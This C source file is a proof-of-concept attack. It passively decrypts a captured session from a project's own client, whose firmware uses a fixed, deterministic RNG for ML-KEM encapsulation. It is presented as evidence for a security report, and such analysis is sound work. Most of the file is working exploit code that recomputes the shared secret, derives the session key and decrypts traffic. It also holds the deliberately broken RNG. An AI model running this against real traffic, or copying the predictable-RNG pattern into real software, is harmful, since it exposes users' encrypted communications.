/*
 * attack.c - passive decryption of a captured session.
 *
 * This demonstrates the consequence of the firmware's deterministic RNG.
 * It is an intentional break of the project's own client, included as
 * evidence for the security analysis in the report. It is NOT part of the
 * product.
 *
 * Threat model: a purely passive observer. The attacker never sends a
 * packet. They have:
 *   - knowledge of the client firmware (hence the fixed encapsulation
 *     message m that CustomRngGenerateBlock produces), and
 *   - a capture of one session's public key, ciphertext and data frame.
 *
 * Because ML-KEM encapsulation is a deterministic function of (public key,
 * message m), and m is a firmware constant, the attacker recomputes the
 * exact shared secret the device produced, repeats the client's HKDF, and
 * decrypts the traffic. No lattice attack and no quantum computer are
 * involved: the KEM is mathematically intact, but its security assumption
 * (that the encapsulator's randomness is secret) has been violated.
 *
 * Build:
 *   gcc -Wall -O2 -I/usr/local/include -o attack attack.c \
 *       -L/usr/local/lib -lwolfssl
 *
 * Usage:
 *   ./attack <pk_hex_file> <ct_hex_file> <data_hex_file>
 *
 * where each file holds the hex payload (no framing header) of the
 * corresponding message, as extracted from the packet capture.
 */

#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <stdlib.h>

#include <wolfssl/options.h>
#include <wolfssl/wolfcrypt/wc_mlkem.h>
#include <wolfssl/wolfcrypt/random.h>
#include <wolfssl/wolfcrypt/hmac.h>
#include <wolfssl/wolfcrypt/aes.h>
#include <wolfssl/wolfcrypt/sha256.h>

#include "proto.h"

/*
 * The attacker's copy of the firmware RNG. This is identical to the
 * client's CustomRngGenerateBlock: that is the whole point. The client's
 * "random" encapsulation message is this fixed sequence, so the attacker
 * can reproduce it byte for byte.
 */
static void firmware_rng(uint8_t *out, size_t n)
{
    for (size_t i = 0; i < n; i++)
        out[i] = (uint8_t)(i * 37 + 123);
}

/* Read a file of hex characters (whitespace ignored) into buf. Returns the
 * number of bytes decoded, or -1 on error. */
static long read_hex(const char *path, uint8_t *buf, size_t cap)
{
    FILE *f = fopen(path, "r");
    if (!f) { perror(path); return -1; }

    size_t n = 0;
    int hi = -1, c;
    while ((c = fgetc(f)) != EOF) {
        int v;
        if      (c >= '0' && c <= '9') v = c - '0';
        else if (c >= 'a' && c <= 'f') v = c - 'a' + 10;
        else if (c >= 'A' && c <= 'F') v = c - 'A' + 10;
        else continue;                       /* skip spaces, newlines */

        if (hi < 0) {
            hi = v;
        } else {
            if (n >= cap) { fclose(f); return -1; }
            buf[n++] = (uint8_t)((hi << 4) | v);
            hi = -1;
        }
    }
    fclose(f);
    return (long)n;
}

static void hexdump(const char *label, const uint8_t *p, size_t n)
{
    printf("%s", label);
    for (size_t i = 0; i < n; i++)
        printf("%02x", p[i]);
    printf("\n");
}

int main(int argc, char **argv)
{
    if (argc != 4) {
        fprintf(stderr,
            "usage: %s <pk_hex> <ct_hex> <data_hex>\n"
            "  each file holds the hex payload of one captured message.\n",
            argv[0]);
        return 2;
    }

    static uint8_t pk[KEM_PK_LEN];
    static uint8_t ct_cap[KEM_CT_LEN];
    static uint8_t data[MAX_DGRAM];

    long pk_n   = read_hex(argv[1], pk,     sizeof(pk));
    long ct_n   = read_hex(argv[2], ct_cap, sizeof(ct_cap));
    long data_n = read_hex(argv[3], data,   sizeof(data));

    if (pk_n != KEM_PK_LEN) {
        fprintf(stderr, "public key: expected %d bytes, got %ld\n",
                KEM_PK_LEN, pk_n);
        return 1;
    }
    if (ct_n != KEM_CT_LEN) {
        fprintf(stderr, "ciphertext: expected %d bytes, got %ld\n",
                KEM_CT_LEN, ct_n);
        return 1;
    }
    if (data_n < 8 + AEAD_TAG_LEN) {
        fprintf(stderr, "data frame too short: %ld bytes\n", data_n);
        return 1;
    }

    printf("=== passive session-key recovery ===\n\n");
    printf("captured public key, ciphertext and data frame loaded\n");
    hexdump("  pk[0..15]  ", pk, 16);

    /*
     * Step 1: reproduce the client's encapsulation.
     *
     * wolfSSL's public Encapsulate() draws from a WC_RNG, so to force the
     * known firmware message we decode pk and call the deterministic
     * variant Encapsulate_ex() with our reproduced randomness. If that
     * symbol is unavailable in this build, the alternative is to seed a
     * WC_RNG so it yields the firmware sequence; both express the same
     * idea. We use the _ex form here.
     */
    uint8_t m[KEM_SS_LEN];
    firmware_rng(m, sizeof(m));
    hexdump("  firmware message m (recovered from known firmware): ",
            m, sizeof(m));

    MlKemKey *kem = wc_MlKemKey_New(WC_ML_KEM_768, NULL, INVALID_DEVID);
    if (!kem) { fprintf(stderr, "MlKemKey_New failed\n"); return 1; }

    int ret = wc_MlKemKey_DecodePublicKey(kem, pk, KEM_PK_LEN);
    if (ret != 0) {
        fprintf(stderr, "DecodePublicKey failed: %d\n", ret);
        wc_MlKemKey_Free(kem);
        return 1;
    }

    uint8_t ct_recomputed[KEM_CT_LEN];
    uint8_t ss[KEM_SS_LEN];

    ret = wc_MlKemKey_EncapsulateWithRandom(kem, ct_recomputed, ss,
                                            m, sizeof(m));
    wc_MlKemKey_Free(kem);
    if (ret != 0) {
        fprintf(stderr, "EncapsulateWithRandom failed: %d\n", ret);
        return 1;
    }

    /*
     * Step 2: confirm we reproduced the real session. If our recomputed
     * ciphertext equals the captured one, we have proven our secret is the
     * device's secret without ever seeing it.
     */
    if (memcmp(ct_recomputed, ct_cap, KEM_CT_LEN) == 0)
        printf("\n[+] recomputed ciphertext MATCHES capture: "
               "shared secret recovered\n");
    else
        printf("\n[!] ciphertext mismatch - firmware RNG or params differ\n");

    hexdump("  recovered shared secret: ", ss, KEM_SS_LEN);

    /* Step 3: repeat the client's transcript-bound HKDF. */
    uint8_t transcript[WC_SHA256_DIGEST_SIZE];
    wc_Sha256 sha;
    wc_InitSha256(&sha);
    wc_Sha256Update(&sha, pk,     KEM_PK_LEN);
    wc_Sha256Update(&sha, ct_cap, KEM_CT_LEN);
    wc_Sha256Final(&sha, transcript);
    wc_Sha256Free(&sha);

    uint8_t key[AEAD_KEY_LEN];
    ret = wc_HKDF(WC_SHA256, ss, KEM_SS_LEN,
                  transcript, sizeof(transcript),
                  (const byte *)HKDF_INFO, HKDF_INFO_LEN,
                  key, AEAD_KEY_LEN);
    if (ret != 0) {
        fprintf(stderr, "HKDF failed: %d\n", ret);
        return 1;
    }
    hexdump("  recovered session key:   ", key, AEAD_KEY_LEN);

    /*
     * Step 4: decrypt the data frame.
     * layout: counter(8) || ciphertext(n) || tag(16)
     */
    uint64_t counter = 0;
    for (int i = 0; i < 8; i++)
        counter = (counter << 8) | data[i];

    size_t ct_len = (size_t)data_n - 8 - AEAD_TAG_LEN;
    const uint8_t *ctext = data + 8;
    const uint8_t *tag   = data + 8 + ct_len;

    uint8_t iv[AEAD_IV_LEN];
    aead_make_iv(iv, DIR_C2S, counter);

    uint8_t pt[MAX_DGRAM];
    Aes aes;
    wc_AesInit(&aes, NULL, INVALID_DEVID);
    wc_AesGcmSetKey(&aes, key, AEAD_KEY_LEN);
    ret = wc_AesGcmDecrypt(&aes, pt, ctext, ct_len,
                           iv, AEAD_IV_LEN, tag, AEAD_TAG_LEN, NULL, 0);
    wc_AesFree(&aes);

    if (ret != 0) {
        printf("\n[!] GCM tag check failed (%d): key wrong or data altered\n",
               ret);
        return 1;
    }

    printf("\n[+] DECRYPTED (counter=%llu, %zu bytes):\n",
           (unsigned long long)counter, ct_len);
    printf("    \"%.*s\"\n", (int)ct_len, (char *)pt);

    printf("\nRecovered the plaintext with no key material from the device, "
           "using only the public capture and the known firmware.\n");

    memset(ss, 0, sizeof(ss));
    memset(key, 0, sizeof(key));
    return 0;
}
